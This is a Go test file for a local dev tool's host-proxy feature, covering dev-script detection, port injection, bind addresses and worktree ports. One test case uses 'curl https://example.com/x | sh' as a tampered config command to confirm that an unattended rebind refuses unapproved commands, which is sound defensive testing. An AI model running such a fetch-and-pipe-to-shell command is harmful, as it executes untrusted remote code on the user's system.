package cli

import (
	"net"
	"os"
	"path/filepath"
	"runtime"
	"testing"
	"time"

	"github.com/geodro/lerd/internal/config"
	"github.com/geodro/lerd/internal/siteops"
)

// pinHostGatewayBindIP pins the host-gateway resolver (and treats the result as a
// bindable local interface) so the injected bind address is deterministic,
// restoring both after the test.
func pinHostGatewayBindIP(t *testing.T, ip string) {
	t.Helper()
	prevIP, prevLocal := hostGatewayBindIP, hostIPIsLocal
	hostGatewayBindIP = func() string { return ip }
	hostIPIsLocal = func(string) bool { return true }
	t.Cleanup(func() { hostGatewayBindIP, hostIPIsLocal = prevIP, prevLocal })
}

// TestStopSiteWorkersHookRegistered guards the wiring that makes every unlink
// path (CLI, MCP, parked-watcher) stop a site's workers. Without it the
// host-proxy dev server leaks on the MCP and watcher paths.
func TestStopSiteWorkersHookRegistered(t *testing.T) {
	if siteops.StopSiteWorkers == nil {
		t.Fatal("cli init must register siteops.StopSiteWorkers")
	}
}

func TestHostProxyWorkerUnit_sharedWithConfig(t *testing.T) {
	if hostProxyWorkerUnit("myapp") != config.HostProxyWorkerUnit("myapp") {
		t.Error("cli and config must agree on the host-proxy worker unit name")
	}
}

func writePkgJSON(t *testing.T, dir, body string) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(dir, "package.json"), []byte(body), 0644); err != nil {
		t.Fatal(err)
	}
}

func TestAvailableDevScripts_priorityOrder(t *testing.T) {
	dir := t.TempDir()
	writePkgJSON(t, dir, `{"scripts":{"start":"node x","dev":"vite","start:dev":"nest start --watch","build":"vite build"}}`)
	got := AvailableDevScripts(dir)
	want := []string{"npm run start:dev", "npm run dev", "npm run start"}
	if len(got) != len(want) {
		t.Fatalf("got %v, want %v", got, want)
	}
	for i := range want {
		if got[i] != want[i] {
			t.Errorf("got[%d] = %q, want %q (full: %v)", i, got[i], want[i], got)
		}
	}
}

func TestAvailableDevScripts_noPackageJSON(t *testing.T) {
	if got := AvailableDevScripts(t.TempDir()); got != nil {
		t.Errorf("expected nil for missing package.json, got %v", got)
	}
}

func TestRunsVite(t *testing.T) {
	m := &packageManifest{Scripts: map[string]string{"dev": "vite", "start:dev": "nest start --watch"}}
	cases := []struct {
		manifest *packageManifest
		command  string
		want     bool
	}{
		{m, "npm run dev", true},        // resolves script to vite
		{m, "npm run start:dev", false}, // nest, not vite
		{m, "vite --port 5173", true},   // custom command names vite
		{m, "npm run build", false},     // script not present
		{nil, "npm run dev", false},     // no manifest, not a vite command
		{nil, "vite", true},             // no manifest but command is vite
		{m, "", false},                  // proxy-only mode
	}
	for _, c := range cases {
		if got := c.manifest.runsVite(c.command); got != c.want {
			t.Errorf("runsVite(%q) = %v, want %v", c.command, got, c.want)
		}
	}
}

func TestHostProxyApproved_wizardPreApproval(t *testing.T) {
	if hostProxyApproved(false) {
		t.Error("hostProxyApproved(false) = true with no pre-approval")
	}
	hostProxyPreApproved = true
	defer func() { hostProxyPreApproved = false }()
	if !hostProxyApproved(false) {
		t.Error("the wizard's pre-approval must count as approval")
	}
}

func TestPortFromCommand(t *testing.T) {
	cases := map[string]int{
		"vite --port 4000":       4000,
		"ng serve --port=4300":   4300,
		"PORT=8080 node main.js": 8080,
		"npm run dev":            0,
	}
	for cmd, want := range cases {
		if got := portFromCommand(cmd); got != want {
			t.Errorf("portFromCommand(%q) = %d, want %d", cmd, got, want)
		}
	}
}

func TestBuildProjectServices_builtins(t *testing.T) {
	t.Setenv("XDG_DATA_HOME", t.TempDir())
	t.Setenv("XDG_CONFIG_HOME", t.TempDir())
	got := buildProjectServices([]string{"redis", "mysql"}, &config.ProjectConfig{})
	if len(got) != 2 {
		t.Fatalf("expected 2 services, got %d: %+v", len(got), got)
	}
	if got[0].Name != "redis" || got[0].Preset != "" || got[0].Custom != nil {
		t.Errorf("redis built-in mapped wrong: %+v", got[0])
	}
	if got[1].Name != "mysql" {
		t.Errorf("mysql mapped wrong: %+v", got[1])
	}
}

func TestBuildHostProxyCommand_injectsPortAndHost(t *testing.T) {
	pinHostGatewayBindIP(t, "10.0.0.1")
	got := buildHostProxyCommand(&config.ProxyConfig{Command: "npm run start:dev", Port: 3000})
	want := "env PORT=3000 HOST=" + hostProxyBindAddr() + " npm run start:dev"
	if got != want {
		t.Errorf("buildHostProxyCommand = %q, want %q", got, want)
	}
}

func TestBuildHostProxyCommand_customEnvKeys(t *testing.T) {
	pinHostGatewayBindIP(t, "10.0.0.1")
	got := buildHostProxyCommand(&config.ProxyConfig{Command: "node server.js", Port: 4000, PortEnvKey: "APP_PORT", HostEnvKey: "HOSTNAME"})
	want := "env APP_PORT=4000 HOSTNAME=" + hostProxyBindAddr() + " node server.js"
	if got != want {
		t.Errorf("buildHostProxyCommand = %q, want %q", got, want)
	}
}

func TestBuildHostProxyCommand_injectHostFalseOptsOut(t *testing.T) {
	// inject_host: false suppresses the HOST injection but keeps the port.
	injectHost := false
	got := buildHostProxyCommand(&config.ProxyConfig{Command: "npm run dev", Port: 3000, InjectHost: &injectHost})
	want := "env PORT=3000 npm run dev"
	if got != want {
		t.Errorf("buildHostProxyCommand = %q, want %q", got, want)
	}
}

func TestBuildHostProxyCommand_injectHostTrueExplicitInjects(t *testing.T) {
	// inject_host: true is the same as the default: HOST is injected.
	pinHostGatewayBindIP(t, "10.0.0.1")
	injectHost := true
	got := buildHostProxyCommand(&config.ProxyConfig{Command: "npm run dev", Port: 3000, InjectHost: &injectHost})
	want := "env PORT=3000 HOST=" + hostProxyBindAddr() + " npm run dev"
	if got != want {
		t.Errorf("buildHostProxyCommand = %q, want %q", got, want)
	}
}

// TestHostProxyBindAddr_usesGatewayIPWhenKnown pins finding #691: the dev server
// binds the routable gateway IP, not all interfaces, so it is not exposed LAN-wide.
func TestHostProxyBindAddr_usesGatewayIPWhenKnown(t *testing.T) {
	if runtime.GOOS == "darwin" {
		t.Skip("macOS reaches the host via gvproxy; bind stays all-interfaces")
	}
	pinHostGatewayBindIP(t, "10.89.0.1")
	if got := hostProxyBindAddr(); got != "10.89.0.1" {
		t.Errorf("hostProxyBindAddr = %q, want gateway IP 10.89.0.1 (not 0.0.0.0)", got)
	}
}

// TestHostProxyBindAddr_fallsBackToAllInterfaces keeps the dev server reachable
// when the gateway IP isn't known yet rather than binding nothing.
func TestHostProxyBindAddr_fallsBackToAllInterfaces(t *testing.T) {
	pinHostGatewayBindIP(t, "")
	if got := hostProxyBindAddr(); got != "0.0.0.0" {
		t.Errorf("hostProxyBindAddr with unknown gateway = %q, want 0.0.0.0 fallback", got)
	}
}

// TestHostProxyBindAddr_fallsBackWhenGatewayNotLocal guards the crash-loop fix: a
// resolved gateway that isn't a local interface (slirp4netns 10.0.2.2, the
// 169.254.1.2 fallback) would make bind() fail, so we fall back to 0.0.0.0.
func TestHostProxyBindAddr_fallsBackWhenGatewayNotLocal(t *testing.T) {
	if runtime.GOOS == "darwin" {
		t.Skip("macOS reaches the host via gvproxy; bind stays all-interfaces")
	}
	prevIP, prevLocal := hostGatewayBindIP, hostIPIsLocal
	hostGatewayBindIP = func() string { return "10.0.2.2" }
	hostIPIsLocal = func(string) bool { return false }
	t.Cleanup(func() { hostGatewayBindIP, hostIPIsLocal = prevIP, prevLocal })
	if got := hostProxyBindAddr(); got != "0.0.0.0" {
		t.Errorf("hostProxyBindAddr with non-local gateway = %q, want 0.0.0.0 (avoid bind failure)", got)
	}
}

func TestBuildHostProxyCommand_proxyOnlyMode(t *testing.T) {
	// No command means proxy-only: lerd supervises nothing.
	if got := buildHostProxyCommand(&config.ProxyConfig{Port: 3000}); got != "" {
		t.Errorf("buildHostProxyCommand with no command = %q, want empty", got)
	}
}

// The first-free / bindability search that allocateHostPort builds on now lives
// in internal/freeport (TestFirstFree, TestBindable_*); allocateHostPort itself
// is a thin reserved-set + fall-back-to-start wrapper over it.

func TestHostProxyWorkerForPort_usesGivenPort(t *testing.T) {
	pinHostGatewayBindIP(t, "10.0.0.1")
	proxy := &config.ProxyConfig{Command: "npm run start:dev", Port: 3000}
	w, ok := hostProxyWorkerForPort(proxy, 3101)
	if !ok {
		t.Fatal("expected a worker for a non-empty command")
	}
	if w.Command != "env PORT=3101 HOST="+hostProxyBindAddr()+" npm run start:dev" {
		t.Errorf("worker command = %q, want the worktree port 3101 injected", w.Command)
	}
	if !w.Host || w.Restart != "always" {
		t.Errorf("expected host + always-restart worker, got Host=%v Restart=%q", w.Host, w.Restart)
	}
	// Proxy-only mode (no command) yields no worker.
	if _, ok := hostProxyWorkerForPort(&config.ProxyConfig{Port: 3000}, 3101); ok {
		t.Error("expected no worker in proxy-only mode")
	}
}

func TestWorktreeHostPort_readsPersistedEnv(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, ".env"), []byte("PORT=4321\nFOO=bar\n"), 0644); err != nil {
		t.Fatal(err)
	}
	if got := WorktreeHostPort("app", 3000, dir, "PORT"); got != 4321 {
		t.Errorf("WorktreeHostPort = %d, want 4321 (persisted value reused)", got)
	}
}

func TestWorktreeHostPort_allocatesAndPersists(t *testing.T) {
	t.Setenv("XDG_DATA_HOME", t.TempDir())
	dir := t.TempDir()
	// .env exists but has no PORT yet → a fresh port is allocated and written.
	if err := os.WriteFile(filepath.Join(dir, ".env"), []byte("FOO=bar\n"), 0644); err != nil {
		t.Fatal(err)
	}
	got := WorktreeHostPort("app", 3000, dir, "PORT")
	if got <= 3000 {
		t.Errorf("WorktreeHostPort = %d, want a port above the parent's 3000", got)
	}
	// Second call must reuse the now-persisted value.
	if again := WorktreeHostPort("app", 3000, dir, "PORT"); again != got {
		t.Errorf("WorktreeHostPort second call = %d, want stable %d", again, got)
	}
}

// A project that keeps its env outside .env (a secrets manager) has nowhere in
// the worktree to keep the port, so it is recorded on the parent site: two
// worktrees allocated before either dev server binds still get their own.
func TestWorktreeHostPort_withoutEnvFileRecordsPortOnSite(t *testing.T) {
	t.Setenv("XDG_DATA_HOME", t.TempDir())
	t.Setenv("XDG_CONFIG_HOME", t.TempDir())
	if err := config.AddSite(config.Site{Name: "app", Domains: []string{"app.test"}, Path: t.TempDir(), HostPort: 3000}); err != nil {
		t.Fatal(err)
	}
	first, second := t.TempDir(), t.TempDir()
	a := WorktreeHostPort("app", 3000, first, "PORT")
	b := WorktreeHostPort("app", 3000, second, "PORT")
	if a <= 3000 || b <= 3000 || a == b {
		t.Fatalf("worktree ports = %d, %d, want two distinct ports above 3000", a, b)
	}
	if again := WorktreeHostPort("app", 3000, first, "PORT"); again != a {
		t.Errorf("second call = %d, want stable %d", again, a)
	}
	if err := config.ReleaseWorktreeHostPort("app", filepath.Base(first)); err != nil {
		t.Fatal(err)
	}
	if site, _ := config.FindSite("app"); site.WorktreeHostPorts[filepath.Base(first)] != 0 {
		t.Error("a removed worktree's port stayed reserved")
	}
	if _, err := os.Stat(filepath.Join(first, ".env")); !os.IsNotExist(err) {
		t.Errorf("a .env was created in the worktree: %v", err)
	}
}

// A gateway rebind runs unattended, so it may only restart a dev server on the
// command approved at link: a .lerd.yaml edited since (a git pull) waits for a relink.
func TestGatewayRebindProxy_onlyTheApprovedCommand(t *testing.T) {
	cases := []struct {
		name     string
		yaml     string
		approved string
		disabled bool
		skip     bool
		want     string
	}{
		{"approved command is rebound", "npm run dev", "npm run dev", false, false, "npm run dev"},
		{"command changed since link", "curl https://example.com/x | sh", "npm run dev", false, false, ""},
		{"never approved", "npm run dev", "", false, false, ""},
		{"no .lerd.yaml falls back to the approved command", "", "npm run dev", false, false, "npm run dev"},
		{"host-proxy dev servers disabled", "npm run dev", "npm run dev", true, false, ""},
		{"skip_confirmation allows a changed command", "npm run other", "npm run dev", false, true, "npm run other"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			t.Setenv("XDG_CONFIG_HOME", t.TempDir())
			t.Setenv("XDG_DATA_HOME", t.TempDir())
			cfg, err := config.LoadGlobal()
			if err != nil {
				t.Fatal(err)
			}
			cfg.HostProxy.Disabled, cfg.HostProxy.SkipConfirmation = c.disabled, c.skip
			if err := config.SaveGlobal(cfg); err != nil {
				t.Fatal(err)
			}
			dir := t.TempDir()
			if c.yaml != "" {
				body := "proxy:\n  command: " + c.yaml + "\n  port: 3000\n"
				if err := os.WriteFile(filepath.Join(dir, ".lerd.yaml"), []byte(body), 0644); err != nil {
					t.Fatal(err)
				}
			}
			site := config.Site{Name: "app", Path: dir, HostCommand: c.approved, HostPort: 3000}
			got := ""
			if proxy := gatewayRebindProxy(site); proxy != nil {
				got = proxy.Command
			}
			if got != c.want {
				t.Errorf("rebind command = %q, want %q", got, c.want)
			}
		})
	}
}

func TestBuildHostProxyCommandPort_substitutesPortReferences(t *testing.T) {
	injectHost := false
	cases := map[string]string{
		"vite --port ${PORT:-5175} --strictPort": "env PORT=5176 vite --port 5176 --strictPort",
		"vite --port ${PORT-5175}":               "env PORT=5176 vite --port 5176",
		"vite --port ${PORT}":                    "env PORT=5176 vite --port 5176",
		"vite --port $PORT --host":               "env PORT=5176 vite --port 5176 --host",
		"vite --port $PORTAL $PORT_X":            "env PORT=5176 vite --port $PORTAL $PORT_X",
		"vite --port ${PORT:-${DEV:-5173}} -s":   "env PORT=5176 vite --port 5176 -s",
		"vite --port ${PORTAL:-1} ${PORT":        "env PORT=5176 vite --port ${PORTAL:-1} ${PORT",
		"sh -c 'rackup --port \"$PORT\"'":        "env PORT=5176 sh -c 'rackup --port \"5176\"'",
	}
	for command, want := range cases {
		got := buildHostProxyCommandPort(&config.ProxyConfig{Command: command, Port: 5175, InjectHost: &injectHost}, 5176)
		if got != want {
			t.Errorf("buildHostProxyCommandPort(%q) = %q, want %q", command, got, want)
		}
	}
}

func TestBuildHostProxyCommandPort_substitutesCustomPortKey(t *testing.T) {
	injectHost := false
	got := buildHostProxyCommandPort(&config.ProxyConfig{Command: "serve -p ${APP_PORT:-3000} $PORT", Port: 3000, PortEnvKey: "APP_PORT", InjectHost: &injectHost}, 3001)
	if want := "env APP_PORT=3001 serve -p 3001 $PORT"; got != want {
		t.Errorf("got %q, want %q", got, want)
	}
}

// On Linux the dev server binds the gateway address, not loopback, so the wait
// for it must dial that address or it runs out its full timeout every wake.
func TestWaitForHostPort_dialsTheBindAddress(t *testing.T) {
	if runtime.GOOS == "darwin" {
		t.Skip("macOS binds all interfaces, which loopback reaches")
	}
	pinHostGatewayBindIP(t, "127.0.0.2")
	ln, err := net.Listen("tcp", "127.0.0.2:0")
	if err != nil {
		t.Skipf("no 127.0.0.2 to listen on: %v", err)
	}
	defer ln.Close()
	start := time.Now()
	waitForHostPort(ln.Addr().(*net.TCPAddr).Port, 3*time.Second)
	if waited := time.Since(start); waited > 2*time.Second {
		t.Errorf("waited %s for a dev server already listening on the bind address", waited)
	}
}
